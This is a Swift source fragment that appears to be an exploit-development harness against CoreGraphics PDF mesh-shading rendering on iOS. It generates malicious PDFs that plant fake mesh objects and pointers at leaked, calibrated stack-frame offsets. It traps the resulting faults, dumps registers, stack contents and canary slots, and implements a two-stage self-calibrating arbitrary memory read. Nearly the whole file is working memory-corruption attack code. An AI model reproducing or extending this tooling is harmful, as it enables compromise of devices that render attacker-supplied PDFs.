            // "it ran" and the live base/scale. The nine ramp slots are then
            // varied independently of out[60..].
            let M = marker
            let one = UInt64(0x3FF0000000000000)
            let ramp: [UInt64]
            switch rampCode {
            case 0: ramp = [M, M, M, M, M, M, M, M, M]          // constant (control)
            case 1: ramp = [M, M, M, M, M, M, M, M, one]        // differs at 44
            case 2: ramp = [one, M, M, M, M, M, M, M, M]        // differs at 36
            case 3: ramp = (0..<9).map { UInt64(0x1000 + $0) }  // graded ascend
            case 4: ramp = [UInt64](repeating: one, count: 9)   // no marker
            case 5: ramp = [M, M, M, M, UInt64(0x1000), M, M, M, M]
            default: ramp = [M, M, M, M, M, M, M, M, M]
            }
            for (i, v) in ramp.enumerated() { slotBits[36 + i] = v }
            // detector: C1[0] = 0xdead0000 -> plant 7x that in the raw array
            slotBits[60] = 7 &* UInt64(0x0000_0000_dead_0000)
        }
        // Generic late slot overrides for the post-loop RenderTriangleMesh
        // experiments: applied after every built-in plant so callers can set
        // the 98 CGFunction output words (which alias the draw frame) freely.
        for (k, v) in slotOverrides where k >= 0 && k < functionOutputs { slotBits[k] = v }
        for (k, src) in slotPtrOverrides where k >= 0 && k < functionOutputs && src >= -1024 && src < 256 {
            slotBits[k] = slot(src)
        }
        var effectiveSlotBits = [Int: UInt64]()
        for (k, v) in slotBits where k >= 0 && k < functionOutputs {
            effectiveSlotBits[k] = v
        }
        let data = ShadingGen.pdfData(r: functionOutputs, slotBits: effectiveSlotBits, pad: 100,
                                      directC0Slots: directC0Slots, omitRange: omitRange)
        let docDir = NSSearchPathForDirectoriesInDomains(
            .documentDirectory, .userDomainMask, true)[0]
        let pdfPath = docDir + "/shading_selftest.pdf"
        try? data.write(to: URL(fileURLWithPath: pdfPath))

        // journal BEFORE the draw (the draw may kill us)
        let journalPath = docDir + "/shading_journal.txt"
        let df = DateFormatter()
        df.dateFormat = "yyyy-MM-dd HH:mm:ss"
        var j = df.string(from: Date())
        let tag = probe2 ? "Q" : (recordsPtr != 0 ? "A"
            : (recordsPtrRel != 0 ? "P"
            : (meshScale != 1 || meshBase != 0 || recordsSlot != 60 ? "E"
                : (scanMode ? "9" : (rampCode >= 0 ? "R" : (gradeMode ? "G" : (paramsSlot == 85 ? "6" : "2")))))))
        j += String(format:
            " FM%@ leak=%#llx fp=%#llx mesh=%#llx recs=%#llx src=%#llx params=%#llx marker=%#llx bound=%#llx off=%#llx cnt=%d safe=%d scale=%#llx mbase=%#llx rslot=%d rprel=%lld tgt=%#llx p2=%d\n",
            tag,
            leak, fp, mesh, slot(recordsSlot), slot(36), slot(paramsSlot), marker,
            bound, fpOff, count, safeRecords ? 1 : 0, meshScale, meshBase,
            recordsSlot, recordsPtrRel,
            recordsPtr != 0 ? recordsPtr
                : (recordsPtrRel != 0 ? fp &+ UInt64(bitPattern: recordsPtrRel) : 0),
            probe2 ? 1 : 0)
        if let h = FileHandle(forWritingAtPath: journalPath) {
            h.seekToEndOfFile()
            h.write(Data(j.utf8))
            h.closeFile()
        } else {
            try? Data(j.utf8).write(to: URL(fileURLWithPath: journalPath))
        }

        guard let doc = CGPDFDocument(URL(fileURLWithPath: pdfPath) as CFURL),
              let page = doc.page(at: 1) else {
            return lines.joined(separator: "\n") + "\npdf: could not open\n"
        }
        guard let ctx = CGContext(
                data: nil, width: 200, height: 200, bitsPerComponent: 8,
                bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
            return lines.joined(separator: "\n") + "\nno context\n"
        }
        let capLen = capBytes > 0 ? capBytes : spanBytes
        let capBase = fp &- UInt64(capLen)
        let capCount = capLen / 8
        let box = DrawBox(ctx: ctx, page: page)
        // Snapshot the draw's frame range inside the handler, at the fault.
        spby_arm_snapshot(capBase, Int32(capCount))
        let trapRC = withExtendedLifetime(box) { () -> Int32 in
            spby_catch_fault(spbyDrawCallback,
                             Unmanaged.passUnretained(box).toOpaque())
        }
        let faulted = trapRC != 0
        let faultSig = trapRC > 0 ? trapRC : 0
        let faultAddr = spby_last_fault_addr()
        // Register state at the faulting instruction (from the C trap's
        // ucontext). drawfp is x29 then; fp is the probe's predicted draw
        // frame, so `fpoff=` is the live calibration error (0 == exact).
        var faultRegs = ""
        if faulted, let fi = spby_last_fault_info() {
            let st = fi.pointee
            // Everything x0..x28: the copy loop keeps the geometry in
            // x9/x10/x11/x13/x14 (src, records base, scale, record value, src
            // address) and x19/x21/x22/x23/x26 (src-array, dest record,
            // params, dest base, record index). All of it is needed to pin
            // the aliasing, so dump the whole file.
            let regs = (0...28)
                .map { String(format: "x%d=%#llx", $0, spby_fault_x(Int32($0))) }
                .joined(separator: " ")
            faultRegs = String(format:
                "pc=%#llx lr=%#llx sp=%#llx drawfp=%#llx fpoff=%#llx %@",
                st.pc, st.lr, st.sp, st.fp, st.fp &- fp, regs)
        }
        if faulted {
            // Frame as it was at the faulting instruction: copied by the
            // C handler before siglongjmp, because the probe's own post-fault
            // calls (String(format:), allocate, vm_read) reuse this stack
            // region and would otherwise read back their own scratch.
            let n = min(capCount, Int(spby_snapshot_words()))
            let buf = UnsafeMutablePointer<UInt64>.allocate(capacity: max(n, 1))
            var unread = 0
            if let p = spby_snapshot() {
                for i in 0..<n { buf[i] = p[i] }
            } else {
                unread = n
            }
            var j3 = String(format:
                " FM6FAULT leak=%#llx fp=%#llx base=%#llx marker=%#llx bound=%#llx cnt=%d n=%d unread=%d sig=%d far=%#llx %@\n",
                leak, fp, capBase, marker, bound, count, n, unread,
                faultSig, faultAddr, faultRegs)
            j3 += (0..<n).map { String(format: "%#llx", buf[$0]) }
                .joined(separator: " ") + "\n"
            // Diagnostics: j3 has been arriving on disk far shorter than the
            // 512 words it claims, so the two halves are written separately and
            // their lengths reported. Localises a short dump to the string
            // build (words file short too) or to the file write.
            let wordsLine = (0..<n).map { String(format: "%#llx", buf[$0]) }
                .joined(separator: " ") + "\n"
            let meta = String(format: "n=%d words=%d headers=%d total=%d wl=%d\n",
                              n, (0..<n).count, j3.count - wordsLine.count,
                              j3.utf8.count, wordsLine.utf8.count)
            try? Data(meta.utf8).write(to: URL(fileURLWithPath: docDir + "/shading_meta.txt"),
                                       options: .atomic)
            try? Data(wordsLine.utf8).write(to: URL(fileURLWithPath: docDir + "/shading_words.txt"),
                                           options: .atomic)
            // The append-only journal hits a per-file size wall (~1.06 MB here)
            // and the write is then truncated mid-line, which silently cut the
            // qwords nearest fp — exactly the ones the slot map needs. So the
            // fault dump also goes to a fixed, truncating file: one fire, one
            // complete dump, no growth.
            try? Data(j3.utf8).write(to: URL(fileURLWithPath: docDir + "/shading_dump.txt"),
                                     options: .atomic)
            if let h = FileHandle(forWritingAtPath: docDir + "/shading_journal.txt") {
                h.seekToEndOfFile()
                h.write(Data(j3.utf8))
                h.closeFile()
            } else {
                let existing = (try? String(contentsOfFile: docDir + "/shading_journal.txt")) ?? ""
                try? (existing + j3).write(toFile: docDir + "/shading_journal.txt",
                                            atomically: true, encoding: .utf8)
            }
            // Direct frame readout for the surviving-write work: selected slots
            // relative to the (calibrated) draw fp, straight out of the in-handler
            // snapshot so the per-command stack move cannot alias them.
            do {
                let cl = Int(capLen)
                func fslot(_ off: Int) -> UInt64 {
                    let i = (cl + off) / 8
                    return (i >= 0 && i < n) ? buf[i] : 0
                }
                var fr = String(format: " FRAME fp=%#llx", fp)
                for (nm, off) in [("s70", -0x1e8), ("s74", -0x1c8), ("s77", -0x1b0),
                                  ("s79", -0x1a0), ("s80", -0x198), ("s85", -0x170),
                                  ("s91", -0x140), ("s92", -0x138), ("s93", -0x130),
                                  ("s94", -0x128), ("s95", -0x120), ("s96", -0x118),
                                  ("s97", -0x110), ("savedsp", -0x148),
                                  ("canary", -0x70), ("s36", -0x2f8)] {
                    fr += String(format: " %@=%#llx", nm, fslot(off))
                }
                lines.append(fr)
            }
            buf.deallocate()
            snap.deallocate()
            if probeWrite {
                var s = String(format: " PROBE addr=%#llx", probeAddr)
                for i in -8..<64 {
                    s += String(format: " p%d=%#llx", i, probeView[i])
                }
                lines.append(s)
            }
            lines.append(String(format:
                "draw FAULTED sig=%d far=%#llx %@ — snapshot %d qwords below fp (unread %d)",
                faultSig, faultAddr, faultRegs, n, unread))
            return lines.joined(separator: "\n") + "\n"
        }
        // Immediate post-return frame snapshot: bare loop, no calls — any
        // call here would reuse the dead draw frame region before scan.
        for i in 0..<snapCount {
            let addr = snapBase &+ UInt64(i * 8)
            let p = UnsafePointer<UInt64>(bitPattern: UInt(addr))
            snap[i] = p != nil ? p!.pointee : 0
        }
        // Now that the data is heap-owned, build the diff-friendly dump.
        var j2 = String(format: " FM%@SNAP leak=%#llx base=%#llx marker=%#llx\n",
                        paramsSlot == 85 ? "6" : "2", leak, snapBase, marker)
        j2 += (0..<snapCount).map { String(format: "%#llx", snap[$0]) }
            .joined(separator: " ") + "\n"
        if let h = FileHandle(forWritingAtPath: docDir + "/shading_journal.txt") {
            h.seekToEndOfFile()
            h.write(Data(j2.utf8))
            h.closeFile()
        } else {
            let existing = (try? String(contentsOfFile: docDir + "/shading_journal.txt")) ?? ""
            try? (existing + j2).write(toFile: docDir + "/shading_journal.txt", atomically: true, encoding: .utf8)
        }
        snap.deallocate()
        if probeWrite {
            var s = String(format: " PROBE addr=%#llx", probeAddr)
            for i in -8..<64 { s += String(format: " p%d=%#llx", i, probeView[i]) }
            lines.append(s)
        }
        lines.append("draw returned — SURVIVED")
        // Inspect the returned bitmap: for a surviving fm23 draw this shows
        // whether _RenderTriangleMesh returned true and the caller's
        // CGContextDrawImage produced non-blank pixels in the output context.
        if let img = ctx.makeImage() {
            if let cf = img.dataProvider?.data {
                let d = cf as Data
                let w = img.width
                let h = img.height
                let bpr = img.bytesPerRow
                var nonzero = 0
                var minv = 255
                var maxv = 0
                var sx = w
                var sy = h
                var ex = -1
                var ey = -1
                var sum: UInt64 = 0
                var hash: UInt64 = 0xcbf29ce484222325
                d.withUnsafeBytes { (raw: UnsafeRawBufferPointer) in
                    let bytes = raw.bindMemory(to: UInt8.self)
                    for y in 0..<h {
                        for x in 0..<w {
                            let p = y * bpr + x
                            if p < bytes.count {
                                let v = bytes[p]
                                if v != 0 {
                                    nonzero += 1
                                    if x < sx { sx = x }
                                    if y < sy { sy = y }
                                    if x > ex { ex = x }
                                    if y > ey { ey = y }
                                }
                                if Int(v) < minv { minv = Int(v) }
                                if Int(v) > maxv { maxv = Int(v) }
                                sum += UInt64(v)
                            }
                        }
                    }
                    for b in bytes {
                        hash = (hash ^ UInt64(b)) &* 0x100000001b3
                    }
                }
                if nonzero == 0 { minv = 0 }
                lines.append(String(format:
                    "bitmap: %dx%d bpr=%d bpp=%d bytes=%d nonzero=%d bbox=(%d,%d)-(%d,%d) min=%d max=%d sum=%llu fnv=%016llx",
                    w, h, bpr, img.bitsPerPixel, d.count, nonzero,
                    sx, sy, ex, ey, minv, maxv, sum, hash))
            } else {
                lines.append("bitmap: makeImage ok but dataProvider.data nil")
            }
            if let png = UIImage(cgImage: img).pngData() {
                let pngPath = docDir + "/shading_bitmap.png"
                try? png.write(to: URL(fileURLWithPath: pngPath))
                lines.append("bitmap png: \(pngPath) (\(png.count) bytes)")
            }
        } else {
            lines.append("bitmap: makeImage returned nil")
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Self-calibrating arbitrary-qword read.
    ///
    /// Why self-calibrating: the draw frame's x29 only relates to `stackLeak()`
    /// by a fixed offset (0xbd0 on this build), but the *leak value itself*
    /// moves between SSH commands because the command handler runs on whichever
    /// GCD worker thread is free — a per-command delta of ~0x3E40000 was
    /// measured. So an absolute target computed from a previous command is
    /// stale. Both draws below are issued from the same nested closure, so they
    /// share one stack depth and therefore one draw-frame x29.
    ///
    /// Stage 1 draws a construction whose span-store base is unmapped
    /// (`out[95]=0x4000000000000000`), trapping inside `cg_shading_type5_draw`
    /// and yielding this launch's true x29. Stage 2 rebuilds the fake mesh with
    /// fp-relative slots computed from that x29 and points the phase-2 records
    /// pointer at `TARGET-0x30`, so the copy loop's `ldr q0,[src]` dereferences
    /// `*(TARGET)` and the fault address *is* the read value (the fm16
    /// absolute-read form, now independent of any prior calibration).
    static func runReadSelf(target: UInt64, relative: Bool) -> String {
        var lines = [String]()
        let leak = stackLeak()
        let predicted = leak &- 0xbd0

        func draw(_ slots: [Int: UInt64]) -> (Int32, UInt64, UInt64, UInt64) {
            let data = ShadingGen.pdfData(r: 98, slotBits: slots, pad: 100)
            let docDir = NSSearchPathForDirectoriesInDomains(
                .documentDirectory, .userDomainMask, true)[0]
            let path = docDir + "/shading_selftest.pdf"
            try? data.write(to: URL(fileURLWithPath: path))
            guard let doc = CGPDFDocument(URL(fileURLWithPath: path) as CFURL),
                  let page = doc.page(at: 1),
                  let ctx = CGContext(
                      data: nil, width: 200, height: 200, bitsPerComponent: 8,
                      bytesPerRow: 0, space: CGColorSpaceCreateDeviceGray(),
                      bitmapInfo: CGImageAlphaInfo.none.rawValue) else {
                return (-2, 0, 0, 0)
            }
            let box = DrawBox(ctx: ctx, page: page)
            let rc = withExtendedLifetime(box) { () -> Int32 in
                spby_catch_fault(spbyDrawCallback,
                                 Unmanaged.passUnretained(box).toOpaque())
            }
            let fi = spby_last_fault_info()
            return (rc, fi?.pointee.fp ?? 0, fi?.pointee.sp ?? 0,
                    spby_last_fault_addr())
        }

        lines.append(String(format: "leak=%#llx predicted=%#llx", leak, predicted))

        // The construction (mesh + records + count) must be complete for the
        // record-fill overflow — and therefore the frame-slot write — to happen
        // at all; a lone out[95] plant renders benignly and never faults. So
        // stage 1 plants the full set at the *predicted* fp and then overrides
        // only the span-store base with an unmapped address.
        func build(fpBase: UInt64, paramsBase: UInt64, records: UInt64,
                   target: UInt64) -> [Int: UInt64] {
            func s(_ k: Int) -> UInt64 {
                fpBase &+ UInt64(bitPattern: Int64((k - 95) * 8)) &- 0x120
            }
            var v = [Int: UInt64]()
            v[70] = 0                        // mesh+0x00 refcount
            v[74] = 1                        // mesh+0x20 scale
            v[77] = 0                        // mesh+0x38 base
            v[79] = 0x101                    // mesh+0x48 bound (sizes the VLA)
            v[80] = records                  // mesh+0x50 records pointer
            v[85] = 0x0000414243444546       // params sink marker
            v[95] = paramsBase               // span-store base / params base
            v[96] = 3                        // triangle count
            v[97] = s(70)                    // mesh object pointer
            _ = target
            return v
        }

        // Stage 1: trap and learn this launch's draw fp.
        let stage1 = build(fpBase: predicted, paramsBase: 0x4000000000000000,
                           records: 0, target: 0)
        let (rc1, fp1, sp1, far1) = draw(stage1)
        lines.append(String(format: "stage1 rc=%d fp=%#llx sp=%#llx far=%#llx",
                            rc1, fp1, sp1, far1))
        guard fp1 != 0 else {
            return lines.joined(separator: "\n") + "\n  no draw frame captured\n"
        }

        let fp = fp1
        func slot(_ k: Int) -> UInt64 {
            fp &+ UInt64(bitPattern: Int64((k - 95) * 8)) &- 0x120
        }
        let targetAddr = relative
            ? fp &+ UInt64(bitPattern: Int64(bitPattern: target))
            : target
        let mesh = slot(70)
        lines.append(String(format: "fp=%#llx mesh=%#llx params=%#llx target=%#llx",
                            fp, mesh, slot(85), targetAddr))

        // Stage 2: same construction at the learned fp, records pointer aimed
        // at TARGET-0x30 so records[6] = *(TARGET) becomes the copy source.
        let stage2 = build(fpBase: fp, paramsBase: slot(85),
                           records: targetAddr &- 0x30, target: targetAddr)
        let (rc2, fp2, sp2, far2) = draw(stage2)
        lines.append(String(format: "stage2 rc=%d fp=%#llx sp=%#llx far=%#llx",
                            rc2, fp2, sp2, far2))
        if fp2 != 0 && fp2 != fp {
            lines.append(String(format: "  ⚠ draw fp moved stage1→stage2 (%#llx→%#llx)",
                                fp, fp2))
        }
        if rc2 != 0, spby_last_fault_info() != nil {
            lines.append(String(format: "pc=%#llx lr=%#llx x24=%#llx x22=%#llx x8=%#llx",
                                spby_last_fault_info()!.pointee.pc,
                                spby_last_fault_info()!.pointee.lr,
                                spby_fault_x(24), spby_fault_x(22), spby_fault_x(8)))
        } else if rc2 == 0 {
            lines.append("stage2 SURVIVED — no deref fault (mesh not honoured?)")
        }
        lines.append(String(format: "read=0x%llx", far2))
        return lines.joined(separator: "\n") + "\n"
    }
}


